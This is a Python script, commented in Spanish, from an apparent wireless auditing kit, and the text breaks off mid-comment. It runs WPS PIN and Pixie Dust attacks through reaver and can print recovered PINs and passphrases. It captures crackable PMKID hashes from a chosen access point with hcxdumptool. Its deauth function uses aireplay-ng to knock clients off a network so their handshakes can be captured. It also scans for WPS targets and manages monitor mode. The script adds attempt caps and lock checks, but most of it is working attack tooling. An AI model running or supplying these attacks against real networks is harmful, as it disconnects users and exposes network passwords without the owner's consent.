#!/usr/bin/env python3
"""Pruebas WiFi acotadas: bloqueo WPS PIN y adquisición PMKID autorizada."""

import argparse
import getpass
import os
from pathlib import Path
import pwd
import re
import resource
import secrets
import shlex
import shutil
import sys
import signal
import subprocess
import tempfile
import time

from oui_lookup import posible_wpsplinter, vendor_de_mac
from wps_capture_utils import estado_wps, etiqueta_modelo, lista_wps, parse_wash_json


MAC = re.compile(r"(?:[0-9A-F]{2}:){5}[0-9A-F]{2}\Z")
IFACE = re.compile(r"[A-Za-z0-9_.-]+\Z")


def limitar_log():
    resource.setrlimit(resource.RLIMIT_FSIZE, (1024 * 1024, 1024 * 1024))


def limitar_captura():
    recurso = 32 * 1024 * 1024
    resource.setrlimit(resource.RLIMIT_FSIZE, (recurso, recurso))


def validar_objetivo(interfaz, bssid, canal):
    if not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    bssid = bssid.upper()
    if not MAC.fullmatch(bssid):
        raise ValueError("BSSID inválido")
    if not 1 <= canal <= 233:
        raise ValueError("canal fuera de 1..233")
    return bssid


def binario(nombre):
    # hostapd/dnsmasq viven en /usr/sbin y el PATH bajo sudo -S puede no verlo
    encontrado = shutil.which(nombre) or shutil.which(
        nombre, path=os.environ.get("PATH", "") + ":/usr/sbin")
    if encontrado:
        return encontrado
    sudo = os.environ.get("SUDO_USER")
    if sudo:
        try:
            ruta = Path(pwd.getpwnam(sudo).pw_dir) / ".local/bin" / nombre
        except KeyError:
            ruta = Path("/ruta/inexistente")
        if ruta.is_file() and os.access(ruta, os.X_OK):
            return str(ruta)
    raise ValueError(f"falta {nombre}")


def wps_pin(interfaz, bssid, canal, intentos=3, seco=False, pixie=False):
    bssid = validar_objetivo(interfaz, bssid, canal)
    if not 1 <= intentos <= 50:
        raise ValueError("--limite-intentos debe estar entre 1 y 50")
    if pixie:
        intentos = 1  # Pixie Dust no fuerza el PIN: captura nonces y los crackea offline
    if seco:
        modo = "Pixie Dust (captura de nonces y crack offline)" if pixie \
            else f"hasta {intentos} pruebas WPS PIN"
        print(f"Plan: wash pasivo y {modo} en {bssid}, canal {canal}")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz ya en modo monitor")
    wash, reaver = binario("wash"), binario("reaver")
    os.umask(0o077)
    with tempfile.TemporaryDirectory(prefix="wps_pin_") as temporal:
        # Como en wifi-wps-scan: con airodump se captura y wash analiza el pcap
        # offline. En chips como el MT7925 el wash en vivo puede no ver un AP
        # que la captura offline sí detecta (ver README).
        texto = ""
        airodump = shutil.which("airodump-ng")
        if airodump:
            base = Path(temporal) / "wps_pin_probe"
            subprocess.run(["timeout", "--signal=INT", "--kill-after=3s", "10",
                            airodump, "-w", str(base), "--output-format", "pcap",
                            "-c", str(canal), interfaz],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                           check=False)
            cap = Path(str(base) + "-01.cap")
            if cap.is_file() and cap.stat().st_size > 24:
                offline = subprocess.run([wash, "-f", str(cap), "-a"],
                                         capture_output=True, timeout=120,
                                         check=False, cwd=temporal)
                texto = offline.stdout.decode(errors="replace")
        if not texto.strip():
            try:
                exploracion = subprocess.run([wash, "-u", "-i", interfaz, "-c", str(canal)],
                                             capture_output=True, timeout=10, check=False,
                                             cwd=temporal)
                texto = exploracion.stdout.decode(errors="replace")
            except subprocess.TimeoutExpired as exc:
                texto = (exc.stdout or b"").decode(errors="replace")
        estado = estado_wps(texto.splitlines(), bssid, canal)
        if estado is None:
            print("WPS no observado; no se enviaron intentos PIN")
            return 3
        if estado[1].lower() in {"yes", "si", "sí", "1"}:
            print("WPS anuncia bloqueo; no se enviaron intentos PIN")
            return 0
        with tempfile.TemporaryFile() as registro:
            orden = [reaver, "-i", interfaz, "-b", bssid, "-c", str(canal)]
            if pixie:
                orden += ["--pixie-dust", "-vv", "-L", "-d", "5"]
            else:
                orden += ["-g", str(intentos), "-d", "5", "-l", "120"]
            if canal > 14:
                orden.append("-5")
            try:
                subprocess.run(orden, stdout=registro, stderr=subprocess.STDOUT,
                               timeout=240 if pixie else 24 * intentos + 60,
                               check=False, cwd=temporal,
                               preexec_fn=limitar_log)
            except subprocess.TimeoutExpired:
                print("Límite temporal alcanzado; prueba WPS inconcluyente")
                return 3
            registro.seek(0)
            crudo = registro.read(65536).decode(errors="replace")
            resumen = crudo.lower()
    if "wps pin:" in resumen or "wpa psk:" in resumen:
        if os.environ.get("AUDITOR_MOSTRAR_SECRETOS") == "1":
            partes = []
            m_pin = re.search(r"WPS PIN:\s*'([^']*)'", crudo, re.IGNORECASE)
            m_psk = re.search(r"WPA PSK:\s*'([^']*)'", crudo, re.IGNORECASE)
            if m_pin:
                partes.append(f"PIN: {m_pin.group(1)}")
            if m_psk:
                partes.append(f"contraseña: {m_psk.group(1)}")
            print("Registro WPS logrado; "
                  + (" · ".join(partes) if partes
                     else "secretos no extraíbles del registro"))
        else:
            print("Registro WPS logrado; PIN y contraseña ocultos "
                  "(--mostrar-secretos para verlos)")
        return 0
    if "rate limiting" in resumen or "locked" in resumen:
        print("Bloqueo o limitación de WPS detectado")
        return 0
    print(f"Hasta {intentos} intentos enviados; resultado inconcluyente, sin clave recuperada")
    return 1


def pmkid(interfaz, bssid, canal, banda=None, segundos=30, salida=None, seco=False):
    bssid = validar_objetivo(interfaz, bssid, canal)
    banda = banda or ("2g" if canal <= 14 else "5g")
    if banda not in {"2g", "5g"}:
        raise ValueError("--banda debe ser 2g o 5g")
    if not 5 <= segundos <= 600:
        raise ValueError("--segundos debe estar entre 5 y 600")
    canal_hcx = f"{canal}{'a' if banda == '2g' else 'b'}"
    if seco:
        print(f"Plan: PMKID de {bssid} en {interfaz}, canal {canal_hcx}, {segundos}s")
        print("hcxdumptool cambiará modo, MAC y canal de esta interfaz durante la captura")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz WiFi dedicada")
    hcx, conversion = binario("hcxdumptool"), binario("hcxpcapngtool")
    os.umask(0o077)
    if salida or os.environ.get("AUDITOR_CAPTURAS_DIR"):
        base = Path(salida or os.environ["AUDITOR_CAPTURAS_DIR"])
    elif os.environ.get("SUDO_USER"):
        base = Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir) / "capturas_wifi"
    else:
        base = Path.home() / "capturas_wifi"
    if base.is_symlink():
        raise ValueError("la salida no puede ser un enlace simbólico")
    base.mkdir(parents=True, exist_ok=True)
    carpeta = Path(tempfile.mkdtemp(prefix="pmkid_", dir=base))

    def ceder_salida():
        if os.environ.get("SUDO_UID") and os.environ.get("SUDO_GID"):
            uid, gid = int(os.environ["SUDO_UID"]), int(os.environ["SUDO_GID"])
            for ruta in carpeta.rglob("*"):
                os.chown(ruta, uid, gid)
            os.chown(carpeta, uid, gid)
    filtro = carpeta / "objetivo.bpf"
    expresion = f"wlan addr3 {bssid.replace(':', '')}"
    compilacion = subprocess.run([hcx, f"--bpfc={expresion}"], capture_output=True,
                                 timeout=10, check=False)
    if compilacion.returncode != 0 or not compilacion.stdout:
        ceder_salida()
        raise ValueError("hcxdumptool no pudo compilar el filtro del BSSID")
    filtro.write_bytes(compilacion.stdout)
    cap = carpeta / "captura.pcapng"
    orden = ["timeout", "--signal=INT", "--kill-after=3s", str(segundos), hcx,
             "-i", interfaz, "-c", canal_hcx, "-w", str(cap), f"--bpf={filtro}",
             "--disable_deauthentication", "--disable_proberequest",
             "--disable_reassociation", "--disable_beacon", "--attemptclientmax=0"]
    with open(os.devnull, "wb") as nada:
        proceso = subprocess.run(orden, stdout=nada, stderr=nada, check=False,
                                 preexec_fn=limitar_captura)
    filtro.unlink(missing_ok=True)
    if proceso.returncode not in {0, 124} or not cap.is_file():
        print("Captura PMKID fallida o vacía")
        ceder_salida()
        return 3
    todos = carpeta / "todos.22000"
    with open(os.devnull, "wb") as nada:
        subprocess.run([conversion, "-o", str(todos), str(cap)], stdout=nada,
                       stderr=nada, timeout=30, check=False)
    objetivo = carpeta / "pmkid_objetivo.22000"
    cantidad = 0
    if todos.is_file():
        with todos.open(encoding="ascii", errors="replace") as entrada, objetivo.open("w") as dest:
            for linea in entrada:
                campos = linea.strip().split("*")
                if len(campos) > 3 and campos[:2] == ["WPA", "01"] and campos[3].lower() == bssid.replace(":", "").lower():
                    dest.write(linea)
                    cantidad += 1
        todos.unlink(missing_ok=True)
    if not cantidad:
        objetivo.unlink(missing_ok=True)
    print(f"PMKID del objetivo: {cantidad}; captura privada: {cap}")
    if cantidad:
        print(f"ARTEFACTO={objetivo}")
        print(f"Analiza por separado: auditor_generico.sh --tipo wifi {objetivo}")
    ceder_salida()
    return 0 if cantidad else 1


def _filas_enriquecidas(texto):
    """Filas normalizadas de una salida de wash, con fabricante/modelo.

    Usa primero el volcado -j (manufacturer/model_name/model_number del
    elemento WPS, si el AP los anunció); si no hay nada ahí, cae al formato
    de tabla de -a (sólo versión/bloqueo) y añade el fabricante por OUI de
    la MAC como estimación aparte.
    """
    filas = parse_wash_json(texto)
    if filas:
        return filas
    return [
        {"bssid": bssid, "canal": canal_ap, "essid": essid, "version": version,
         "locked": lock, "manufacturer": "", "model_name": "", "model_number": "",
         "device_name": ""}
        for bssid, canal_ap, version, lock, essid in lista_wps(texto.splitlines())
    ]


def wps_scan(interfaz, canal=None, segundos=20, seco=False):
    """Escaneo pasivo de objetivos WPS: lista APs con WPS, si anuncian
    bloqueo, y el fabricante/modelo que el propio router difunde en el
    elemento de información WPS (o, en su defecto, el fabricante del chip
    de red estimado por el OUI de la MAC).

    Método principal: captura con airodump-ng y analiza el pcap con wash -f.
    En chips como el mt7925, wash en vivo no ve los beacons; el análisis
    offline funciona de forma fiable. Sin airodump-ng se usa wash en vivo.
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if canal is not None and not 1 <= canal <= 233:
        raise ValueError("canal fuera de 1..233")
    if not 10 <= segundos <= 1200:
        raise ValueError("--segundos debe estar entre 10 y 1200")
    if seco:
        objetivo = f"canal {canal}" if canal else "barrido de canales"
        print(f"Plan: wash pasivo {segundos}s en {interfaz} ({objetivo}); sin enviar paquetes")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz ya en modo monitor")
    wash = binario("wash")
    os.umask(0o077)
    filas = []
    with tempfile.TemporaryDirectory(prefix="wps_scan_") as temporal:
        airodump = shutil.which("airodump-ng")
        if airodump:
            base = Path(temporal) / "wps_scan"
            orden_cap = [airodump, "-w", str(base), "--output-format", "pcap"]
            orden_cap += (["-c", str(canal)] if canal else ["--band", "bg"])
            orden_cap.append(interfaz)
            subprocess.run(["timeout", "--signal=INT", "--kill-after=3s",
                            str(segundos), *orden_cap],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                           check=False)
            cap = Path(str(base) + "-01.cap")
            if cap.is_file() and cap.stat().st_size > 24:
                offline = subprocess.run([wash, "-f", str(cap), "-a", "-j"],
                                         capture_output=True, timeout=120,
                                         check=False, cwd=temporal)
                filas = _filas_enriquecidas(offline.stdout.decode(errors="replace"))
        else:
            orden = [wash, "-u", "-a", "-j", "-i", interfaz]
            if canal:
                orden += ["-c", str(canal)]
            try:
                exploracion = subprocess.run(orden, capture_output=True,
                                             timeout=segundos, check=False,
                                             cwd=temporal)
                texto = exploracion.stdout.decode(errors="replace")
            except subprocess.TimeoutExpired as exc:
                texto = (exc.stdout or b"").decode(errors="replace")
            filas = _filas_enriquecidas(texto)
    if not filas:
        print("Sin APs con WPS observados; el escaneo no demuestra ausencia de WPS")
        return 1
    candidatos = 0
    avisos_wpsplinter = []
    for fila in filas:
        bssid, canal_ap = fila["bssid"], fila["canal"]
        bloqueado = fila["locked"].lower() in {"yes", "si", "sí", "1"}
        # «sin bloqueo anunciado» no demuestra vulnerabilidad: sólo indica que
        # el beacon no reporta lock; puede no admitir PIN o tener protección real.
        marca = "sin bloqueo anunciado" if not bloqueado else "bloqueado"
        if not bloqueado:
            candidatos += 1
        vendor_oui = vendor_de_mac(bssid)
        modelo = etiqueta_modelo(fila, vendor_oui)
        extra = f" · {modelo}" if modelo else ""
        print(f"{bssid} canal {canal_ap} WPS {fila['version']} {marca} "
              f"{fila['essid']}{extra}".rstrip())
        vendor_anunciado = fila.get("manufacturer") or vendor_oui or ""
        if posible_wpsplinter(vendor_anunciado):
            avisos_wpsplinter.append(bssid)
    if candidatos:
        print(f"{candidatos} objetivo(s) WPS sin bloqueo anunciado; prueba acotada: "
              f"auditor_generico.sh --tipo wifi-wps-pin --interfaz {interfaz} "
              f"--bssid <BSSID> --canal <canal>")
    if avisos_wpsplinter:
        print(f"\nAviso informativo: {len(avisos_wpsplinter)} AP(s) con fabricante que "
              "figura en el listado público de WPSplinter (desbordamiento en el "
              "reensamblado EAP de WPS del stack Broadcom; sin CVE, sin PoC público, "
              "sin confirmar si este equipo en concreto está afectado): "
              + ", ".join(avisos_wpsplinter))
        print("Esta herramienta no comprueba ni explota ese fallo: desactiva WPS si no lo "
              "usas y consulta a tu operadora si hay firmware que lo corrija.")
    return 0


def deauth(interfaz, bssid, cliente=None, golpes=10, seco=False):
    """Inyección de desautenticación con aireplay-ng para forzar el 4-way handshake."""
    bssid = validar_objetivo(interfaz, bssid, 1)
    if cliente is not None:
        cliente = cliente.upper()
        if not MAC.fullmatch(cliente):
            raise ValueError("MAC de cliente inválida")
    if not 1 <= golpes <= 200:
        raise ValueError("--golpes debe estar entre 1 y 200")
    destino = f"al cliente {cliente}" if cliente else "a todos los clientes"
    if seco:
        print(f"Plan: aireplay-ng --deauth {golpes} -a {bssid}"
              f"{f' -c {cliente}' if cliente else ''} en {interfaz}; "
              f"desconecta temporalmente {destino} para forzar el 4-way handshake")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo e interfaz ya en modo monitor")
    aireplay = binario("aireplay-ng")
    orden = [aireplay, "--ignore-negative-one", "-0", str(golpes), "-a", bssid]
    if cliente:
        orden += ["-c", cliente]
    orden.append(interfaz)
    os.umask(0o077)
    with tempfile.TemporaryDirectory(prefix="deauth_") as temporal:
        try:
            proceso = subprocess.run(orden, capture_output=True,
                                     timeout=6 * golpes + 60, check=False, cwd=temporal)
        except subprocess.TimeoutExpired:
            print("aireplay-ng superó su límite temporal; inyección inconcluyente")
            return 3
    resumen = proceso.stdout.decode(errors="replace") + proceso.stderr.decode(errors="replace")
    if "send failed" in resumen.lower():
        print("Inyección fallida: el kernel rechazó los paquetes. "
              "Comprueba que la interfaz está en modo monitor real")
        return 3
    if proceso.returncode != 0:
        print(f"aireplay-ng terminó con código {proceso.returncode}; inyección inconcluyente")
        return 3
    print(f"{golpes} desautenticaciones enviadas a {bssid} ({destino}); "
          "captura el handshake con hcxdumptool/airodump-ng mientras se reconectan")
    return 0


def _interfaces_wifi():
    """Nombres de las interfaces WiFi presentes (tengan o no driver cargado)."""
    base = Path("/sys/class/net")
    if not base.is_dir():
        return []
    return sorted(p.parent.name for p in base.glob("*/wireless"))


def _interfaz_predeterminada():
    """Interfaz de la ruta por defecto (probable conexión a internet), o None."""
    ip = shutil.which("ip")
    if not ip:
        return None
    try:
        salida = subprocess.run([ip, "-o", "route", "show", "default"],
                                capture_output=True, text=True, timeout=5,
                                check=False).stdout
    except (OSError, subprocess.TimeoutExpired):
        return None
    m = re.search(r"\bdev\s+(\S+)", salida)
    return m.group(1) if m else None


def _modo_interfaz(interfaz):
    """'monitor'/'managed'/otro según iw, o None si no se puede saber."""
    iw = shutil.which("iw")
    if not iw:
        return None
    try:
        salida = subprocess.run([iw, "dev", interfaz, "info"], capture_output=True,
                                text=True, timeout=5, check=False).stdout
    except (OSError, subprocess.TimeoutExpired):
        return None
    m = re.search(r"\btype\s+(\S+)", salida)
    return m.group(1) if m else None


def listar_interfaces_wifi():
    """Imprime las interfaces WiFi detectadas, su modo actual y si son la
    interfaz con la ruta por defecto (la que probablemente te da internet:
    pasarla a modo monitor te desconecta)."""
    interfaces = _interfaces_wifi()
    if not interfaces:
        print("No se detectaron interfaces WiFi en /sys/class/net")
        return 1
    predeterminada = _interfaz_predeterminada()
    print(f"{'INTERFAZ':<16}{'MODO':<26}{'RUTA POR DEFECTO'}")
    for interfaz in interfaces:
        modo = _modo_interfaz(interfaz) or "desconocido (instala iw)"
        marca = "sí — ¡cuidado, es tu conexión!" if interfaz == predeterminada else "no"
        print(f"{interfaz:<16}{modo:<26}{marca}")
    return 0


def _interfaces_monitor():
    """Interfaces cuyo tipo declarado por iw es 'monitor'."""
    iw = shutil.which("iw")
    if not iw:
        return []
    try:
        salida = subprocess.run([iw, "dev"], capture_output=True, text=True,
                                timeout=5, check=False).stdout
    except (OSError, subprocess.TimeoutExpired):
        return []
    nombre = None
    monitores = []
    for linea in salida.splitlines():
        partes = linea.split()
        if len(partes) >= 2 and partes[0] == "Interface":
            nombre = partes[1]
        elif len(partes) >= 2 and partes[0] == "type" and partes[1] == "monitor" and nombre:
            monitores.append(nombre)
    return monitores


def activar_monitor(interfaz, forzar=False):
    """Pone la interfaz en modo monitor y DEVUELVE el nombre real a usar.

    Prefiere airmon-ng: en chips como el mt7925 (MediaTek) la interfaz
    creada con `iw dev X set type monitor` existe pero airodump-ng no
    consigue sintonizarla (ioctl SIOCSIWMODE: Operation not supported),
    mientras que la <iface>mon de airmon-ng sí funciona. airmon-ng hace
    además `check kill` (tumba NetworkManager), así que al desactivar hay
    que resucitarlo.
    """
    airmon = shutil.which("airmon-ng")
    if airmon:
        antes = set(_interfaces_monitor())
        subprocess.run([airmon, "check", "kill"], capture_output=True,
                       timeout=90, check=False)
        arranque = subprocess.run([airmon, "start", interfaz],
                                  capture_output=True, text=True, timeout=90,
                                  check=False)
        nuevos = [m for m in _interfaces_monitor() if m not in antes]
        if nuevos:
            return nuevos[0]
        # airmon-ng dice "already enabled": la monitor ya existía
        existentes = [m for m in _interfaces_monitor() if m.startswith(interfaz)]
        if existentes:
            return existentes[0]
        if _modo_interfaz(interfaz) == "monitor":
            return interfaz
        detalle = (arranque.stderr or arranque.stdout).strip().splitlines()
        raise ValueError("airmon-ng no creó una interfaz monitor"
                         + (f": {detalle[-1]}" if detalle else ""))
    ip = shutil.which("ip")
    iw = shutil.which("iw")
    if not ip or not iw:
        raise ValueError("faltan 'ip' y/o 'iw' (sudo apt-get install -y iw iproute2)")
    subprocess.run([ip, "link", "set", interfaz, "down"], check=False, timeout=10)
    cambio = subprocess.run([iw, "dev", interfaz, "set", "type", "monitor"],
                            capture_output=True, text=True, timeout=10, check=False)
    subprocess.run([ip, "link", "set", interfaz, "up"], check=False, timeout=10)
    if cambio.returncode != 0 or _modo_interfaz(interfaz) != "monitor":
        detalle = (cambio.stderr or cambio.stdout).strip()
        raise ValueError(f"no se pudo poner {interfaz} en modo monitor"
                         + (f": {detalle}" if detalle else ""))
    return interfaz


def _evento(texto):
    """Diario de eventos del kit en disco (eventos.log, junto a los logs de
    escaneo). Cada línea se hace fsync al instante: si la placa se cae duro
    (Orange Pi Zero en monitor) o el SSH muere a mitad, el post-mortem sigue
    legible tras el reinicio con --tipo eventos."""
    try:
        ruta = _dir_listas().parent / "eventos.log"
        ruta.parent.mkdir(parents=True, exist_ok=True)
        with ruta.open("a", encoding="utf-8") as fh:
            fh.write(f"{time.strftime('%F %T')} pid={os.getpid()} {texto}\n")
            fh.flush()
            os.fsync(fh.fileno())
    except Exception:
        pass  # el diario es diagnóstico: jamás rompe la operación real


def _reconectar_wpa(base):
    """Reconexión en imágenes SIN NetworkManager (wpa_supplicant pelado o
    wpa-roam, como las Armbian legacy de la Orange Pi Zero): reasociar hace
    que wpa_supplicant vuelva a conectar la red guardada tras un cambio de
    MAC o de modo; después se empuja al cliente DHCP si la imagen no lo
    hace solo. Devuelve True si wpa_cli aceptó la orden."""
    wpa_cli = shutil.which("wpa_cli")
    if not wpa_cli:
        _evento(f"reconectar {base}: sin wpa_cli, no se puede reasociar")
        return False
    time.sleep(2)  # tras el link up el supplicant necesita un instante
    # al cambiar la MAC el supplicant deja la interfaz INTERFACE_DISABLED
    # (se desconectó él solo) y reconnect responde FAIL mientras esté así.
    # Ojo: «wpa_cli -i X enable» NO vale (esta versión lo toma por
    # ENABLE_NETWORK y exige id de red); la orden que reactiva la interfaz
    # es set_network_mode 0
    r = subprocess.run([wpa_cli, "-i", base, "set_network_mode", "0"],
                       capture_output=True, text=True, timeout=15,
                       check=False)
    _evento(f"reconectar {base}: set_network_mode 0 rc={r.returncode} "
            f"salida={(r.stdout or '').strip()[:60]!r}")
    # reassociate/reauthenticate fallan FAIL si el supplicant ya se desconectó
    # solo; reconnect es el que reactiva la conexión automática. Y ojo:
    # reauthenticate responde «OK» sin completar la asociación (es de
    # 802.1X; con WPA2-PSK deja el supplicant colgado) — el único criterio
    # válido es wpa_state=COMPLETED, no lo que dice la orden
    def _estado_wpa():
        est = subprocess.run([wpa_cli, "-i", base, "status"],
                             capture_output=True, text=True, timeout=15,
                             check=False)
        return next((l.split("=", 1)[1] for l in (est.stdout or "").splitlines()
                     if l.startswith("wpa_state=")), "?")

    estado = "?"
    for accion in ("reassociate", "reauthenticate", "reconnect"):
        r = subprocess.run([wpa_cli, "-i", base, accion],
                           capture_output=True, text=True, timeout=15,
                           check=False)
        _evento(f"reconectar {base}: wpa_cli {accion} rc={r.returncode} "
                f"salida={(r.stdout or '').strip()[:60]!r}")
        if r.returncode != 0 or "FAIL" in (r.stdout or "").upper():
            continue
        for _ in range(4):  # hasta 8 s a que la asociación termine
            time.sleep(2)
            estado = _estado_wpa()
            if estado == "COMPLETED":
                break
        if estado == "COMPLETED":
            _evento(f"reconectar {base}: {accion} → COMPLETED")
            break
        _evento(f"reconectar {base}: {accion} aceptada pero "
                f"wpa_state={estado}; pruebo la siguiente orden")
    else:
        _evento(f"reconectar {base}: agotadas las tres órdenes "
                f"(wpa_state={estado})")
        return _ultimo_recurso_dhcp(base)
    _empujar_dhcp(base)
    return _ultimo_recurso_dhcp(base)


def _empujar_dhcp(base):
    """Pedir IP al cliente DHCP que exista tras una asociación: dhcpcd →
    dhclient → systemd-networkd (renew/reconfigure). Anotado en el diario."""
    for cliente, args in (("dhcpcd", ("-n",)), ("dhclient", ("-1",))):
        exe = shutil.which(cliente)
        if exe:
            r = subprocess.run([exe, *args, base], capture_output=True,
                               timeout=30, check=False)
            _evento(f"dhcp {base}: {cliente} rc={r.returncode}")
            return
    networkctl = shutil.which("networkctl")
    if networkctl:
        for orden in ("renew", "reconfigure"):
            r = subprocess.run([networkctl, orden, base],
                               capture_output=True, timeout=30, check=False)
            _evento(f"dhcp {base}: networkctl {orden} rc={r.returncode}")
            if r.returncode == 0:
                return
    _evento(f"dhcp {base}: sin cliente DHCP "
            "(dhcpcd/dhclient/networkd) a quien empujar")


def _ultimo_recurso_dhcp(base):
    """Si tras wpa+DHCP la interfaz sigue sin IPv4, ifdown/ifup: en las
    imágenes Armbian (ifupdown + wpa-roam) el que de verdad rehace toda la
    cadena supplicant→asociación→DHCP es ifupdown; wpa_cli suelto no puede.
    Devuelve True si hay IP o si no se pudo comprobar (no mentir con éxito)."""
    ip_exe = shutil.which("ip")
    if not ip_exe:
        return True

    def _tiene_ip():
        r = subprocess.run([ip_exe, "-4", "-o", "addr", "show", base],
                           capture_output=True, text=True, timeout=10,
                           check=False)
        return " inet " in (r.stdout or "")

    time.sleep(5)
    if _tiene_ip():
        return True
    ifdown, ifup = shutil.which("ifdown"), shutil.which("ifup")
    if not (ifdown and ifup):
        # sin ifupdown (Armbian con netplan/networkd): el último recurso es
        # reiniciar la unidad del supplicant
        return reiniciar_supplicant(base)
    _evento(f"reconectar {base}: sin IP tras wpa+DHCP; ifdown/ifup {base} "
            "(último recurso ifupdown)")
    subprocess.run([ifdown, base], capture_output=True, timeout=60,
                   check=False)
    subprocess.run([ifup, base], capture_output=True, timeout=60,
                   check=False)
    time.sleep(8)
    if _tiene_ip():
        _evento(f"reconectar {base}: ifup devolvió IP")
        return True
    _evento(f"reconectar {base}: sigue sin IP tras ifdown/ifup")
    return reiniciar_supplicant(base)


def _unidades_supplicant(base):
    """Unidades systemd que mantienen el wpa_supplicant de la interfaz. El
    nombre varía por imagen (netplan-wpa-<iface>, wpa_supplicant@<iface>):
    se descubren con list-units, nunca se adivinan."""
    systemctl = shutil.which("systemctl")
    if not systemctl:
        return []
    unidades = []
    lista = subprocess.run([systemctl, "list-units", "--type=service",
                            "--all", "--no-legend"],
                           capture_output=True, text=True, timeout=15,
                           check=False)
    for linea in (lista.stdout or "").splitlines():
        nombre = linea.split(None, 1)[0]
        if (f"netplan-wpa-{base}" in nombre
                or f"wpa_supplicant@{base}" in nombre):
            unidades.append(nombre)
    return unidades


def _esperar_ip(base, segundos):
    ip_exe = shutil.which("ip")
    if not ip_exe:
        time.sleep(3)
        return True
    fin = time.time() + segundos
    while time.time() < fin:
        time.sleep(2)
        r = subprocess.run([ip_exe, "-4", "-o", "addr", "show", base],
                           capture_output=True, text=True, timeout=10,
                           check=False)
        if " inet " in (r.stdout or ""):
            return True
    return False


def reiniciar_supplicant(base):
    """Último recurso en imágenes sin ifupdown (Armbian con systemd-networkd
    y netplan/wpa_supplicant@): reiniciar la unidad que mantiene el
    supplicant de la interfaz rehace toda la máquina de estados
    supplicant→asociación, y networkd renueva la IP al ver portadora nueva.
    El nombre de la unidad varía por imagen: se descubre con list-units
    (netplan-wpa-<iface>, wpa_supplicant@<iface>) y se prueba también
    wpa_supplicant a secas."""
    systemctl = shutil.which("systemctl")
    if not systemctl:
        _evento(f"reiniciar supplicant {base}: sin systemctl, nada que "
                "intentar")
        return False
    unidades = _unidades_supplicant(base)
    unidades.append("wpa_supplicant")
    for unidad in unidades:
        _evento(f"reiniciar supplicant {base}: systemctl restart {unidad}")
        subprocess.run([systemctl, "restart", unidad], capture_output=True,
                       timeout=60, check=False)
        if _esperar_ip(base, 20):
            _evento(f"reiniciar supplicant {base}: {unidad} devolvió IP")
            return True
        _evento(f"reiniciar supplicant {base}: {unidad} no devolvió IP")
    return False


def desactivar_monitor(interfaz):
    """Saca la interfaz de modo monitor y devuelve la base gestionada."""
    _evento(f"monitor desactivar {interfaz}")
    airmon = shutil.which("airmon-ng")
    if airmon and _modo_interfaz(interfaz) == "monitor":
        subprocess.run([airmon, "stop", interfaz], capture_output=True,
                       timeout=90, check=False)
    if _modo_interfaz(interfaz) == "monitor":
        ip = shutil.which("ip")
        iw = shutil.which("iw")
        subprocess.run([ip, "link", "set", interfaz, "down"], check=False, timeout=10)
        subprocess.run([iw, "dev", interfaz, "set", "type", "managed"],
                       capture_output=True, timeout=10, check=False)
        subprocess.run([ip, "link", "set", interfaz, "up"], check=False, timeout=10)
    base = interfaz
    if interfaz.endswith("mon"):
        # la base gestionada solo es la interfaz sin el sufijo «mon» si esa
        # base existe de verdad como WiFi (una gestionada legítima llamada
        # p. ej. «mimon» no debe confundirse con «mi»)
        candidato = interfaz[:-3]
        if candidato in _interfaces_wifi():
            base = candidato
    nmcli = shutil.which("nmcli")
    if nmcli:
        # airmon-ng check kill se llevó NetworkManager por delante: si está
        # muerto, resucítalo antes de reconectar la interfaz base.
        nm = subprocess.run(["systemctl", "is-active", "NetworkManager"],
                            capture_output=True, text=True, timeout=10, check=False)
        if nm.stdout.strip() != "active":
            subprocess.run(["systemctl", "start", "NetworkManager"],
                           capture_output=True, timeout=30, check=False)
        subprocess.run([nmcli, "device", "connect", base], capture_output=True,
                       timeout=15, check=False)
        recon = "se ha pedido a NetworkManager que la reconecte"
    elif _reconectar_wpa(base):
        recon = "wpa_supplicant ha reasociado la red guardada (sin 'nmcli')"
    else:
        recon = "sin 'nmcli' ni 'wpa_cli' NO se ha podido pedir la reconexión"
    return base, recon


def wifi_monitor(interfaz, accion, forzar=False, seco=False):
    """Activa o desactiva el modo monitor de una interfaz WiFi propia.

    No ataca nada: es el equivalente a `airmon-ng start/stop`, necesario
    antes de usar wifi-wps-scan, wifi-wps-pin, wifi-pmkid o wifi-deauth.
    Poner en modo monitor la interfaz que te da internet o SSH te
    desconecta; por eso se niega sobre la interfaz de la ruta por defecto
    salvo que confirmes con --forzar.
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError("interfaz inválida")
    if accion not in ("activar", "desactivar"):
        raise ValueError("--accion debe ser 'activar' o 'desactivar'")
    if interfaz not in _interfaces_wifi() and _modo_interfaz(interfaz) != "monitor":
        raise ValueError(f"'{interfaz}' no aparece como interfaz WiFi en /sys/class/net "
                          "(usa --listar para ver las disponibles)")
    predeterminada = _interfaz_predeterminada()
    riesgo = accion == "activar" and interfaz == predeterminada
    if riesgo and not forzar:
        raise ValueError(f"'{interfaz}' es la interfaz con la ruta por defecto (probablemente "
                          "tu conexión a internet o la que sostiene esta sesión). Activar modo "
                          "monitor la desconectará. Usa otra interfaz/adaptador, o repite con "
                          "--forzar si de verdad quieres desconectarla")
    if seco:
        aviso_riesgo = " (¡desconectará tu conexión actual!)" if riesgo else ""
        print(f"Plan: {accion} modo monitor en {interfaz}{aviso_riesgo}")
        return 0
    if os.geteuid() != 0:
        raise ValueError("requiere sudo")
    if accion == "activar":
        monitor = activar_monitor(interfaz, forzar)
        _evento(f"monitor ACTIVADO: {interfaz} → {monitor}")
        # línea máquina-legible (estilo ARTEFACTO=): el ciclo diferido del
        # bash necesita el nombre REAL de la monitora, que decide airmon-ng
        print(f"MONITOR={monitor}")
        print(f"{monitor} en modo monitor. Úsala tal cual en wifi-escanear/"
              f"wifi-wps-scan/wifi-wps-pin/wifi-pmkid/wifi-deauth/wifi-wpsplinter; "
              f"cuando termines, desactívala con --tipo monitor --interfaz {monitor} "
              f"--accion desactivar")
        return 0
    base, recon = desactivar_monitor(interfaz)
    # no afirmar éxito a ciegas: verificar el modo final de la base Y que la
